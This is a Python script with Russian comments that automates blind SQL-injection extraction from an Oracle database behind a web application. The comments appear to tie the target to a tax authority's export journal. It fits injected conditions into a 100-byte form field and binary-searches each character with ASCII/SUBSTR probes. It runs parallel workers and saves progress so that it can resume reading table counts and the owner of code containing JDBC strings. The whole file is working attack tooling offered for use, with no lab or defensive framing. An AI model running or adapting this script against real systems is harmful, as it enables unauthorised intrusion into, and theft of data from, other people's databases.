"""Очередь побайтных чтений с докачкой: метаданные экземпляра и строки исходника.

Задачи идут в порядке ценности; каждая сохраняет прочитанные позиции, поэтому
запуск можно продолжать с любого места. Диапазонная проба (≈8 запросов на
символ) используется везде, где помещается в 100 байт поля; иначе — равенство.

    python3 pass_pipeline.py            # очередь целиком
    python3 pass_pipeline.py min_file_name
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
STATE = os.path.join(ROOT, 'data', 'grp', 'pass_pipeline.json')
LOG = os.path.join(ROOT, 'data', 'grp', 'pass_pipeline.log')
WORKERS = 6
TIMEOUT = 90

# Порядок проб: символы по реальной частоте в коде.
ORDER = [32, 95, 40, 41, 44, 46, 39, 69, 84, 65, 78, 73, 83, 79, 82, 76, 67, 68, 85,
         77, 71, 86, 87, 66, 70, 72, 80, 75, 81, 74, 88, 89, 90, 90, 10, 48, 49, 50,
         51, 52, 53, 54, 55, 56, 57, 58, 59, 61, 43, 45, 42, 47, 59, 58, 33, 34, 37,
         62, 60, 92, 94, 96, 124, 126, 35, 36, 64, 38, 36, 44, 46, 58, 39, 91, 93]
ORDER += [c for c in range(32, 127) if c not in ORDER]

TASKS = [
    # пункт 4: журнал выгрузки МНС — сколько таблиц экспорта в схеме
    ('count_export_tables', "(SELECT COUNT(*) FROM USER_TABLES WHERE TABLE_NAME LIKE 'EXPORT%')", 8),
    # пункт 1: есть ли таблица с JDBC в имени, и кто владеет исходниками с маркером
    ('count_jdbc_tables', "(SELECT COUNT(*) FROM USER_TABLES WHERE TABLE_NAME LIKE '%JDBC%')", 8),
    ('owner_of_jdbc_src', "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc')!=0)", 40),
]


def log(msg):
    line = '%s  %s' % (time.strftime('%H:%M:%S'), msg)
    with open(LOG, 'a', encoding='utf-8') as fh:
        fh.write(line + '\n')
    print(line, flush=True)


def load():
    if os.path.exists(STATE):
        try:
            with open(STATE, encoding='utf-8') as fh:
                return json.load(fh)
        except ValueError:
            pass
    return {}


def save(state):
    tmp = STATE + '.tmp'
    with open(tmp, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)
    os.replace(tmp, STATE)


def patch_timeout():
    """Ответ приложения под нагрузкой дольше 30 с — поднимаем таймаут."""
    import rows as rows_mod

    original = rows_mod.post

    def post(frame, timeout=30):
        return original(frame, timeout=TIMEOUT)

    pa.rows.post = post


OVERHEAD = {'anchor': 17, 'or': 8}   # «УНП'AND(» + условие + «)--»


def fits(cond_len, mode):
    return OVERHEAD[mode] + cond_len <= pa.MAX_PAYLOAD


def plan(expr):
    """Режим и форма проб по ДЛИНЕ САМОЙ ДЛИННОЙ пробы.

    Бинарный поиск ходит трёхзначными границами, а позиция растёт до трёх
    цифр — считаем по ним, иначе проба не помещается в поле и поиск
    схлопывается на ложном ответе.
    """
    longest_range = len('ASCII(SUBSTR(' + expr + ',100))BETWEEN 255 AND 255')
    longest_eq = len('ASCII(SUBSTR(' + expr + ',100))=255')
    for mode in ('anchor', 'or'):
        if fits(longest_range, mode):
            return mode, 'range'
    for mode in ('anchor', 'or'):
        if fits(longest_eq, mode):
            return mode, 'eq'
    return None, None


def read_task(key, expr, maxlen):
    state = load()
    chars = {int(k): v for k, v in (state.get(key) or {}).items()}
    mode, form = plan(expr)
    if mode is None:
        log('%s: условие не помещается' % key)
        return None
    log('%s: режим %s, форма %s' % (key, mode, form))
    seen = []

    def probe(cond):
        if OVERHEAD[mode] + len(cond.encode('utf-8')) > pa.MAX_PAYLOAD:
            log('  %s: проба не помещается (%d B) — %s' % (key, OVERHEAD[mode] + len(cond.encode('utf-8')), cond[:60]))
            return None
        try:
            value = pa.oracle(cond, mode=mode)
            if not seen:
                seen.append(True)
                log('  %s: первая проба → %s (%s)' % (key, value, cond[:60]))
            return value
        except Exception as exc:  # noqa: BLE001
            if not seen:
                seen.append(True)
                log('  %s: исключение %s: %s | %s' % (key, type(exc).__name__,
                                                     str(exc)[:80], cond[:60]))
            return None

    def confirmed(pos, code):
        """Подтверждение символа отдельной пробой равенства."""
        return probe('ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, code))

    def read_position(pos):
        for _attempt in range(3):
            if form == 'range':
                # Диапазонная форма: бинарный поиск кода символа (≈8 проб).
                if not probe('ASCII(SUBSTR(%s,%d))BETWEEN 1 AND 255' % (expr, pos)):
                    continue
                lo, hi = 1, 255
                while lo < hi:
                    mid = (lo + hi + 1) // 2
                    if probe('ASCII(SUBSTR(%s,%d))BETWEEN %d AND 255'
                             % (expr, pos, mid)):
                        lo = mid
                    else:
                        hi = mid - 1
                if confirmed(pos, lo):
                    return pos, lo
                continue
            for code in ORDER:
                if probe('ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, code)):
                    if confirmed(pos, code):
                        return pos, code
                    break
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = [p for p in range(1, maxlen + 1) if p not in chars]
        while pending:
            step = pending[:WORKERS * 3]
            pending = pending[len(step):]
            for pos, res in pool.map(read_position, step):
                if res is not None:
                    chars[pos] = res
            state[key] = {str(k): v for k, v in chars.items()}
            save(state)
            log('  %s: %d/%d позиций' % (key, len(chars), maxlen))
    text = ''.join(chr(chars[p]) for p in sorted(chars))
    state[key + '__text'] = text
    save(state)
    log('%s → %r' % (key, text))
    return text


def main():
    patch_timeout()
    wanted = sys.argv[1:] or None
    for key, expr, maxlen in TASKS:
        if wanted and key not in wanted:
            continue
        try:
            read_task(key, expr, maxlen)
        except Exception as exc:  # noqa: BLE001
            log('%s: сбой %s' % (key, str(exc)[:80]))


if __name__ == '__main__':
    main()
